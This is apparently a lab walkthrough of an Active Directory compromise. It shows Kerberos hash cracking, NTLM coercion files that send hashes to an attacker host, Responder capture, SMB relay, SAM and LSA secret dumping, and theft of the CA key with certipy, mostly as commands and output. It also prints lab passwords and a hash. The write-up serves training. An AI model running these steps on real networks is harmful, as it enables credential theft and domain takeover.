[-] Principal: sgina - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: s.gina - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: serenog - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: sereno - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: sereno.g - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: sereno.gina - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: gs - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: taylorspivey - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: taylor.spivey - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: taylorsp - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: taylspiv - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: taylors - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: t.spivey - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: tspivey - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: staylor - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: s.taylor - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: spiveyt - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: spivey - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: spivey.t - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: spivey.taylor - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: ts - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: morgan - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: morganpearson - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: morgan.pearson - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: morganpe - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: morgpear - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: morganp - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: m.pearson - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: mpearson - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: pmorgan - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: p.morgan - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: pearsonm - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: pearson - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: pearson.m - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: pearson.morgan - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: mp - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: john - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: johnreed - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: john.reed - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: johnr - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: jreed - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: rjohn - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: r.john - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: reedj - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: reed - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: reed.j - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: reed.john - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: jr - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: seth - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: sethrider - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: seth.rider - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: sethride - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: sethr - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: s.rider - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: srider - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: rseth - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: r.seth - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: riders - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: rider - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: rider.s - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: rider.seth - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
```

```
└─# cat hash.krb
$krb5tgs$23$*j.reed$TRI.LAB$j.reed*<REDACTED>
```

* I tried to crack this with `hashcat`

```
hashcat -m 13100 krb.hash /usr/share/wordlists/rockyou.txt -O
```

```
└─# hashcat -m 13100 krb.hash /usr/share/wordlists/rockyou.txt -O
hashcat (v8.1.0) starting

nvmlDeviceGetFanSpeed(): Not Supported

CUDA API (CUDA 13.2)
====================
* Device #01: NVIDIA GeForce RTX 5060 Laptop GPU, 6453/7702 MB, 26MCU

OpenCL API (OpenCL 3.0 CUDA 13.2.88)
====================================
- Platform #01: NVIDIA CUDA [NVIDIA Corporation]
  * Device #02: NVIDIA GeForce RTX 5060 Laptop GPU, skipped

OpenCL API (OpenCL 3.0 PoCL 7.1+debian  Linux, None+Asserts, RELOC, SPIR-V, LLVM 21.1.8, SLEEF, DISTRO, POCL_DEBUG)
===================================================================================================================
- Platform #02: Portable Computing Language [The pocl project]
  * Device #03: cpu-skylake-avx512-AMD Ryzen 9 8940HX with Radeon Graphics, skipped

Minimum password length supported by kernel: 0
Maximum password length supported by kernel: 31
Minimum salt length supported by kernel: 0
Maximum salt length supported by kernel: 51

Dictionary cache hit:
* Filename..: /usr/share/wordlists/rockyou.txt
* Passwords.: 14344392
* Bytes.....: 139921507

Hashes: 1 digests; 1 unique digests, 1 unique salts
Bitmaps: 13 bits, 8192 entries, 0x00001fff mask, 32768 bytes
Rules: 1

Optimizers applied:
* Optimized-Kernel
* Zero-Byte
* Not-Iterated
* Single-Hash
* Single-Salt

Watchdog: Temperature abort trigger set to 90c

Cracked hashes are saved to the potfile /root/.local/share/hashcat/hashcat.potfile

Host memory allocated for this attack: 586 MB (8358 MB free)

Approaching final keyspace - workload adjusted.

Session..........: hashcat
Status...........: Exhausted
Hash.Mode........: 13100 (Kerberos 5, etype 23, TGS-REP)
Hash.Target......: $krb5tgs$23$*j.reed$TRI.LAB$j.reed*$0245c44b35b4f88...9e273b
Time.Started.....: Fri Dec 25 22:14:30 2026 (1 sec)
Time.Estimated...: Fri Dec 25 22:14:31 2026 (0 secs)
Kernel.Feature...: Optimized Kernel (password length 0-31 bytes)
Guess.Base.......: Feed (/usr/share/wordlists/rockyou.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#01........: 14275.4 kH/s (1.07ms) @ Accel:1023 Loops:1 Thr:32 Vec:1
Recovered........: 0/1 (0.00%) Digests, 0 (0.00%) new
Progress.........: 14344392/14344392 (100.00%)
Rejected.........: 3101/14344392 (0.02%)
Restore.Point....: 14344392/14344392 (100.00%)
Restore.Sub......: #01:0/0
Candidate.Engine.: Host Generator + PCIe
Candidates.#01...: 08881414 -> $HEX[042a0337c2a156616d6f732103]
Hardware.Mon.#01.: Temp: 50c Util: 12% Core:1980MHz Mem:12001MHz Bus:8x5

Started: Fri Dec 25 22:14:29 2026
Stopped: Fri Dec 25 22:14:32 2026

```

* I was not able to crack with regular `rockyou` i tried again with rule `OneRuleToRuleThemAll.rule`

```
hashcat -m 13100 krb.hash /usr/share/wordlists/rockyou.txt -O -r OneRuleToRuleThemAll.rule
```

```
└─# hashcat -m 13100 krb.hash /usr/share/wordlists/rockyou.txt -O -r ../OneRuleToRuleThemAll.rule
hashcat (v8.1.0) starting

nvmlDeviceGetFanSpeed(): Not Supported

CUDA API (CUDA 13.2)
====================
* Device #01: NVIDIA GeForce RTX 5060 Laptop GPU, 6419/7702 MB, 26MCU

OpenCL API (OpenCL 3.0 CUDA 13.2.88)
====================================
- Platform #01: NVIDIA CUDA [NVIDIA Corporation]
  * Device #02: NVIDIA GeForce RTX 5060 Laptop GPU, skipped

OpenCL API (OpenCL 3.0 PoCL 7.1+debian  Linux, None+Asserts, RELOC, SPIR-V, LLVM 21.1.8, SLEEF, DISTRO, POCL_DEBUG)
===================================================================================================================
- Platform #02: Portable Computing Language [The pocl project]
  * Device #03: cpu-skylake-avx512-AMD Ryzen 9 8940HX with Radeon Graphics, skipped

Minimum password length supported by kernel: 0
Maximum password length supported by kernel: 31
Minimum salt length supported by kernel: 0
Maximum salt length supported by kernel: 51

Dictionary cache hit:
* Filename..: /usr/share/wordlists/rockyou.txt
* Passwords.: 14344392
* Bytes.....: 139921507

Hashes: 1 digests; 1 unique digests, 1 unique salts
Bitmaps: 13 bits, 8192 entries, 0x00001fff mask, 32768 bytes
Rules: 51997

Optimizers applied:
* Optimized-Kernel
* Zero-Byte
* Not-Iterated
* Single-Hash
* Single-Salt

Watchdog: Temperature abort trigger set to 90c

Cracked hashes are saved to the potfile /root/.local/share/hashcat/hashcat.potfile

Host memory allocated for this attack: 586 MB (8378 MB free)

$krb5tgs$23$*j.reed$TRI.LAB$j.reed*<REDACTED>:<REDACTED>

Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 13100 (Kerberos 5, etype 23, TGS-REP)
Hash.Target......: $krb5tgs$23$*j.reed$TRI.LAB$j.reed*$0245c44b35b4f88...9e273b
Time.Started.....: Fri Dec 25 22:17:26 2026 (1 sec)
Time.Estimated...: Fri Dec 25 22:17:27 2026 (0 secs)
Kernel.Feature...: Optimized Kernel (password length 0-31 bytes)
Guess.Base.......: Feed (/usr/share/wordlists/rockyou.txt)
Guess.Mod........: Rules (../OneRuleToRuleThemAll.rule), 51997 rules
Guess.Queue......: 1/1 (100.00%)
Speed.#01........:   729.2 MH/s (95.81ms) @ Accel:330 Loops:255 Thr:32 Vec:1
Recovered........: 1/1 (100.00%) Digests, 1 (100.00%) new
Progress.........: 980283194/745865350824 (0.13%)
Rejected.........: 103994/980283194 (0.01%)
Restore.Point....: 0/14344392 (0.00%), Amplifier:51997
Restore.Sub......: #01:3315/0
Candidate.Engine.: Device Generator
Candidates.#01...: ku123456 -> DOWN2EARTH
Hardware.Mon.#01.: Temp: 76c Util:100% Core:2752MHz Mem:12001MHz Bus:8x5

Started: Fri Dec 25 22:17:24 2026
Stopped: Fri Dec 25 22:17:27 2026
```

## NTLM Coercion

```
nxc smb machines_ip.txt -u j.reed -p Utah123 --shares
```

```
└─# nxc smb machines_ip.txt -u j.reed -p Utah123 --shares
SMB         10.1.63.79      445    SWIM-SRV         [*] Windows Server 2022 Build 20348 x64 (name:SWIM-SRV) (domain:tri.lab) (signing:True) (SMBv1:None)
SMB         10.1.152.69     445    BIKE-SRV         [*] Windows Server 2022 Build 20348 x64 (name:BIKE-SRV) (domain:tri.lab) (signing:True) (SMBv1:None)
SMB         10.1.25.137     445    RUN-SRV          [*] Windows Server 2022 Build 20348 x64 (name:RUN-SRV) (domain:tri.lab) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.63.79      445    SWIM-SRV         [+] tri.lab\j.reed:Utah123
SMB         10.1.152.69     445    BIKE-SRV         [+] tri.lab\j.reed:Utah123
SMB         10.1.25.137     445    RUN-SRV          [+] tri.lab\j.reed:Utah123
SMB         10.1.152.69     445    BIKE-SRV         [*] Enumerated shares
SMB         10.1.152.69     445    BIKE-SRV         Share           Permissions     Remark
SMB         10.1.152.69     445    BIKE-SRV         -----           -----------     ------
SMB         10.1.152.69     445    BIKE-SRV         ADMIN$                          Remote Admin
SMB         10.1.152.69     445    BIKE-SRV         C$                              Default share
SMB         10.1.152.69     445    BIKE-SRV         IPC$            READ            Remote IPC
SMB         10.1.63.79      445    SWIM-SRV         [*] Enumerated shares
SMB         10.1.63.79      445    SWIM-SRV         Share           Permissions     Remark
SMB         10.1.63.79      445    SWIM-SRV         -----           -----------     ------
SMB         10.1.63.79      445    SWIM-SRV         ADMIN$                          Remote Admin
SMB         10.1.63.79      445    SWIM-SRV         C$                              Default share
SMB         10.1.63.79      445    SWIM-SRV         IPC$            READ            Remote IPC
SMB         10.1.63.79      445    SWIM-SRV         TransitionZone$ READ,WRITE
SMB         10.1.25.137     445    RUN-SRV          [*] Enumerated shares
SMB         10.1.25.137     445    RUN-SRV          Share           Permissions     Remark
SMB         10.1.25.137     445    RUN-SRV          -----           -----------     ------
SMB         10.1.25.137     445    RUN-SRV          ADMIN$                          Remote Admin
SMB         10.1.25.137     445    RUN-SRV          C$                              Default share
SMB         10.1.25.137     445    RUN-SRV          IPC$            READ            Remote IPC
SMB         10.1.25.137     445    RUN-SRV          NETLOGON        READ            Logon server share
SMB         10.1.25.137     445    RUN-SRV          SYSVOL          READ            Logon server share
Running nxc against 3 targets ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ 100% 0:00:00
```

* We have a share which have `read/write` permissions on which we can abuse by doing `NTLM Coercion` attack
* I use `ntlm_theft` to generate all types of files

```
ntlm_theft --server <YOUR-IP> -f '@' -g all
```

```
└─# ntlm_theft --server <YOUR-IP> -f '@' -g all
Created: @/@.scf (BROWSE TO FOLDER)
Created: @/@-(url).url (BROWSE TO FOLDER)
Created: @/@-(icon).url (BROWSE TO FOLDER)
Created: @/@.lnk (BROWSE TO FOLDER)
Created: @/@.rtf (OPEN)
Created: @/@-(stylesheet).xml (OPEN)
Created: @/@-(fulldocx).xml (OPEN)
Created: @/@.htm (OPEN FROM DESKTOP WITH CHROME, IE OR EDGE)
Created: @/@-(handler).htm (OPEN FROM DESKTOP WITH CHROME, IE OR EDGE)
Created: @/@-(includepicture).docx (OPEN)
Created: @/@-(remotetemplate).docx (OPEN)
Created: @/@-(frameset).docx (OPEN)
Created: @/@-(externalcell).xlsx (OPEN)
Created: @/@.wax (OPEN)
Created: @/@.m3u (OPEN IN WINDOWS MEDIA PLAYER ONLY)
Created: @/@.asx (OPEN)
Created: @/@.jnlp (OPEN)
Created: @/@.application (DOWNLOAD AND OPEN)
Created: @/@.pdf (OPEN AND ALLOW)
Created: @/zoom-attack-instructions.txt (PASTE TO CHAT)
Created: @/@.library-ms (BROWSE TO FOLDER)
Created: @/Autorun.inf (BROWSE TO FOLDER)
Created: @/desktop.ini (BROWSE TO FOLDER)
Created: @/@.theme (THEME TO INSTALL)
Created: @/@.bat (BROWSE TO FOLDER)
Generation Complete.
```

* I used `smbclient` to keep all those generated files from `ntlm_theft` in that share `TransitionZone$`

```
smbclient '//10.1.63.79/TransitionZone$' -U 'tri.lab/j.reed%Utah123'
```

```
└─# smbclient '//10.1.63.79/TransitionZone$' -U 'tri.lab/j.reed%Utah123'
Try "help" to get a list of possible commands.
smb: \> prompt off
smb: \> recurse on
smb: \> mput *
putting file @/Autorun.inf as \@\Autorun.inf (0.1 kB/s) (average 0.1 kB/s)
putting file @/@-(frameset).docx as \@\@-(frameset).docx (9.3 kB/s) (average 4.6 kB/s)
putting file @/@.lnk as \@\@.lnk (1.8 kB/s) (average 3.6 kB/s)
putting file @/@.bat as \@\@.bat (0.0 kB/s) (average 2.6 kB/s)
putting file @/@-(stylesheet).xml as \@\@-(stylesheet).xml (0.1 kB/s) (average 2.1 kB/s)
putting file @/@.application as \@\@.application (1.3 kB/s) (average 2.0 kB/s)
putting file @/@-(handler).htm as \@\@-(handler).htm (0.1 kB/s) (average 1.7 kB/s)
putting file @/@.odt as \@\@.odt (5.6 kB/s) (average 2.2 kB/s)
putting file @/@-(remotetemplate).docx as \@\@-(remotetemplate).docx (16.7 kB/s) (average 4.2 kB/s)
putting file @/@-(externalcell).xlsx as \@\@-(externalcell).xlsx (4.7 kB/s) (average 4.3 kB/s)
putting file @/@.pdf as \@\@.pdf (0.6 kB/s) (average 3.9 kB/s)
putting file @/@.wax as \@\@.wax (0.0 kB/s) (average 3.6 kB/s)
putting file @/@-(url).url as \@\@-(url).url (0.1 kB/s) (average 3.3 kB/s)
putting file @/@.scf as \@\@.scf (0.1 kB/s) (average 3.1 kB/s)
putting file @/@-(includepicture).docx as \@\@-(includepicture).docx (8.8 kB/s) (average 3.5 kB/s)
putting file @/@.asx as \@\@.asx (0.1 kB/s) (average 3.3 kB/s)
putting file @/@-(icon).url as \@\@-(icon).url (0.1 kB/s) (average 3.1 kB/s)
putting file @/@.m3u as \@\@.m3u (0.0 kB/s) (average 2.9 kB/s)
putting file @/desktop.ini as \@\desktop.ini (0.0 kB/s) (average 2.8 kB/s)
putting file @/@-(fulldocx).xml as \@\@-(fulldocx).xml (43.3 kB/s) (average 5.5 kB/s)
putting file @/@.htm as \@\@.htm (0.1 kB/s) (average 5.3 kB/s)
putting file @/zoom-attack-instructions.txt as \@\zoom-attack-instructions.txt (0.1 kB/s) (average 5.0 kB/s)
putting file @/@.library-ms as \@\@.library-ms (1.0 kB/s) (average 4.8 kB/s)
putting file @/@.theme as \@\@.theme (1.5 kB/s) (average 4.7 kB/s)
putting file @/@.rtf as \@\@.rtf (0.1 kB/s) (average 4.5 kB/s)
putting file @/@.jnlp as \@\@.jnlp (0.2 kB/s) (average 4.4 kB/s)
smb: \> exit
```

* I now ran `reponder`

```
responder -I tun0 -dP
```

```
└─# responder -I tun0 -dP
                                         __
  .----.-----.-----.-----.-----.-----.--|  |.-----.----.
  |   _|  -__|__ --|  _  |  _  |     |  _  ||  -__|   _|
  |__| |_____|_____|   __|_____|__|__|_____||_____|__|
                   |__|

[+] You don't have an IPv6 address assigned on tun0.

[*] Tips jar:
    USDT -> 0xCc98c1D3b8cd9b717b5257827102940e4E17A19A
    BTC  -> bc1q9360jedhhmps5vpl3u05vyg4jryrl52dmazz49

[+] Poisoners:
    LLMNR                      [ON]
    NBT-NS                     [ON]
    MDNS                       [ON]
    DNS                        [ON]
    DHCP                       [ON]
    DHCPv6                     [OFF]

[+] Servers:
    HTTP server                [OFF]
    HTTPS server               [ON]
    WPAD proxy                 [OFF]
    Auth proxy                 [ON]
    SMB server                 [ON]
    Kerberos server            [ON]
    SQL server                 [ON]
    FTP server                 [ON]
    IMAP server                [ON]
    POP3 server                [ON]
    SMTP server                [ON]
    DNS server                 [ON]
    LDAP server                [ON]
    MQTT server                [ON]
    RDP server                 [ON]
    DCE-RPC server             [ON]
    WinRM server               [ON]
    SNMP server                [ON]

[+] HTTP Options:
    Always serving EXE         [OFF]
    Serving EXE                [OFF]
    Serving HTML               [OFF]
    Upstream Proxy             [OFF]

[+] Poisoning Options:
    Analyze Mode               [OFF]
    Force WPAD auth            [OFF]
    Force Basic Auth           [OFF]
    Force LM downgrade         [OFF]
    Force ESS downgrade        [OFF]

[+] Generic Options:
    Responder NIC              [tun0]
    Responder IP               [10.200.148.230]
    Responder IPv6             [::1]
    Challenge set              [random]
    Don't Respond To Names     ['ISATAP', 'ISATAP.LOCAL']
    Don't Respond To MDNS TLD  ['_DOSVC']
    TTL for poisoned response  [default]

[+] Current Session Variables:
    Responder Machine Name     [WIN-FGDCAD54VQD]
    Responder Domain Name      [0IRL.LOCAL]
    Responder DCE-RPC Port     [46617]

[*] Version: Responder 3.2.2.0
[*] Author: Laurent Gaffie, <lgaffie@secorizon.com>

[+] Listening for events...

[!] Error starting UDP server on port 5355, check permissions or other servers running.
[!] Error starting UDP server on port 5353, check permissions or other servers running.
[SMB] NTLMv2-SSP Client   : 10.1.63.79
[SMB] NTLMv2-SSP Username : TRI\e.ackerlund
[SMB] NTLMv2-SSP Hash     : e.ackerlund::TRI:0b2a96b19b2a5a71:<REDACTED>
```

* I got a `NTLMv2` hash for the user `e.ackerlund`
* Now i used `hashcat` to crack this hash with `rockyou.txt` which got `exhausted` and reran hashcat with the rule `OneRuleToRuleThemAll.rule` which too didn’t crack

## SMB Relaying

* Even though till now in our nxc cmd’s nxc showed smb signing is enabled on all 3 machines but that’s not the case
* SMB signing is diabled on `BIKE-SRV` and `SWIM-SRV`
* In SMB Relay we can relay the `NTLMv2` hash to other machines which have `SMB Signing disabled` using `impacket-ntlmrelayx` which can dump the `SAM` on the other machine to which the `NTLMv2` hash got relayed to
* This only works when the `relayed user` is `local admin` on the `relayed machine`

```
impacket-ntlmrelayx -t smb://BIKE-SRV -smb2support
```

![ntlmrelayx dumping sam](<../.gitbook/assets/image 1 (15).png>)

ntlmrelayx dumping sam

* After so many tries by `imapacket-ntlmrelayx` we get the `SAM` with `local administrator hash`
* Now i run `nxc` with `--lsa`

```
nxc smb 10.1.152.69 -u administrator -H <REDACTED> --lsa
```

```
└─# nxc smb 10.1.152.69 -u administrator -H <REDACTED> --lsa
SMB         10.1.152.69     445    BIKE-SRV         [*] Windows Server 2022 Build 20348 x64 (name:BIKE-SRV) (domain:tri.lab) (signing:True) (SMBv1:None)
SMB         10.1.152.69     445    BIKE-SRV         [+] tri.lab\administrator:9a6434f863c1835d5f1baf39a544ad57 (Pwn3d!)
SMB         10.1.152.69     445    BIKE-SRV         [*] Dumping LSA secrets
SMB         10.1.152.69     445    BIKE-SRV         TRI.LAB/Administrator:<REDACTED> (2025-10-03 22:30:08)
SMB         10.1.152.69     445    BIKE-SRV         TRI.LAB/m.pearson:<REDACTED> (2025-10-06 05:25:20)
SMB         10.1.152.69     445    BIKE-SRV         TRI\BIKE-SRV$:aes256-cts-hmac-sha1-96:<REDACTED>
SMB         10.1.152.69     445    BIKE-SRV         TRI\BIKE-SRV$:aes128-cts-hmac-sha1-96:<REDACTED>
SMB         10.1.152.69     445    BIKE-SRV         TRI\BIKE-SRV$:des-cbc-md5:<REDACTED>
SMB         10.1.152.69     445    BIKE-SRV         TRI\BIKE-SRV$:plain_password_hex:<REDACTED>
SMB         10.1.152.69     445    BIKE-SRV         dpapi_machinekey:<REDACTED>
SMB         10.1.152.69     445    BIKE-SRV         [+] Dumped 8 LSA secrets to /root/.nxc/logs/lsa/BIKE-SRV_10.1.152.69_2026-12-25_233903.secrets and /root/.nxc/logs/lsa/BIKE-SRV_10.1.152.69_2026-12-25_233903.cached
```

* I tried to crack `dcc2` hash for `m.pearson` with hashcat

```
hashcat -m 2100 dcc2.hash /usr/share/wordlists/rockyou.txt
```

![using hashcat to show password of cracked dcc2 hash](<../.gitbook/assets/image 2 (14).png>)

* I ran `nxc` to validate credentials for `m.pearson`

```
 └─# nxc smb machines_ip.txt -u m.pearson -p <REDACTED>
SMB         10.1.63.79      445    SWIM-SRV         [*] Windows Server 2022 Build 20348 x64 (name:SWIM-SRV) (domain:tri.lab) (signing:True) (SMBv1:None)
SMB         10.1.152.69     445    BIKE-SRV         [*] Windows Server 2022 Build 20348 x64 (name:BIKE-SRV) (domain:tri.lab) (signing:True) (SMBv1:None)
SMB         10.1.25.137     445    RUN-SRV          [*] Windows Server 2022 Build 20348 x64 (name:RUN-SRV) (domain:tri.lab) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.63.79      445    SWIM-SRV         [+] tri.lab\m.pearson:<REDACTED> (Pwn3d!)
SMB         10.1.152.69     445    BIKE-SRV         [+] tri.lab\m.pearson:<REDACTED>
SMB         10.1.25.137     445    RUN-SRV          [+] tri.lab\m.pearson:<REDACTED>
Running nxc against 3 targets ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ 100% 0:00:00
```

```
nxc smb 10.1.63.79 -u m.pearson -p <REDACTED> -x whoami
```

```
└─# nxc smb 10.1.63.79 -u m.pearson -p <REDACTED> -x whoami
SMB         10.1.63.79      445    SWIM-SRV         [*] Windows Server 2022 Build 20348 x64 (name:SWIM-SRV) (domain:tri.lab) (signing:True) (SMBv1:None)
SMB         10.1.63.79      445    SWIM-SRV         [+] tri.lab\m.pearson:<REDACTED> (Pwn3d!)
SMB         10.1.63.79      445    SWIM-SRV         [+] Executed command via wmiexec
SMB         10.1.63.79      445    SWIM-SRV         tri\m.pearson
```

* `m.pearson domain user` is local administrator on `SWIM-SRV`

## Golden Certificate (Method - 1)

* I ran `certipy-ad` to find any vulnerable templates

```
└─# certipy-ad find -u m.pearson -p '2silver' -dc-ip 10.1.25.137 -vuln -stdout
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Finding certificate templates
[*] Found 33 certificate templates
[*] Finding certificate authorities
[*] Found 1 certificate authority
[*] Found 11 enabled certificate templates
[*] Finding issuance policies
[*] Found 13 issuance policies
[*] Found 0 OIDs linked to templates
[*] Retrieving CA configuration for 'tri-CA' via RRP
[!] Failed to connect to remote registry. Service should be starting now. Trying again...
[*] Successfully retrieved CA configuration for 'tri-CA'
[*] Checking web enrollment for CA 'tri-CA' @ 'SWIM-SRV.tri.lab'
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[*] Enumeration output:
Certificate Authorities
  0
    CA Name                             : tri-CA
    DNS Name                            : SWIM-SRV.tri.lab
    Certificate Subject                 : CN=tri-CA, DC=tri, DC=lab
    Certificate Serial Number           : 53518E5377D781B84B1AB058ADF46298
    Certificate Validity Start          : 2025-10-03 22:17:55+00:00
    Certificate Validity End            : 2124-10-03 22:27:55+00:00
    Web Enrollment
      HTTP
        Enabled                         : False
      HTTPS
        Enabled                         : False
    User Specified SAN                  : Disabled
    Request Disposition                 : Issue
    Enforce Encryption for Requests     : Enabled
    Active Policy                       : CertificateAuthority_MicrosoftDefault.Policy
    Permissions
      Owner                             : TRI.LAB\Administrators
      Access Rights
        ManageCa                        : TRI.LAB\Administrators
                                          TRI.LAB\Domain Admins
                                          TRI.LAB\Enterprise Admins
        ManageCertificates              : TRI.LAB\Administrators
                                          TRI.LAB\Domain Admins
                                          TRI.LAB\Enterprise Admins
        Enroll                          : TRI.LAB\Authenticated Users
Certificate Templates                   : [!] Could not find any certificate templates

```

* From the `certipy-ad` output we can see that our `CA` is running on `SWIM-SRV.tri.lab`
* We know that `m.pearson` is `local administrator` on that system we can do `golden certificate` attack using `certipy-ad ca`

```
certipy-ad ca -u m.pearson -p <REDACTED> -ns 10.1.25.137 -target SWIM-SRV -config 'SWIM-SRV\tri-CA' -backup
```

```
└─# certipy-ad ca -u m.pearson -p <REDACTED> -ns 10.1.25.137 -target SWIM-SRV -config 'SWIM-SRV\tri-CA' -backup
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[!] DNS resolution failed: All nameservers failed to answer the query SWIM-SRV. IN A: Server Do53:10.1.25.137@53 answered SERVFAIL
[!] Use -debug to print a stacktrace
[*] Creating new service for backup operation
[*] Creating backup
[*] Retrieving backup
[*] Got certificate and private key
[*] Backing up original PFX/P12 to 'pfx.p12'
[*] Backed up original PFX/P12 to 'pfx.p12'
[*] Saving certificate and private key to 'tri-CA.pfx'
[*] Wrote certificate and private key to 'tri-CA.pfx'
[*] Cleaning up

```

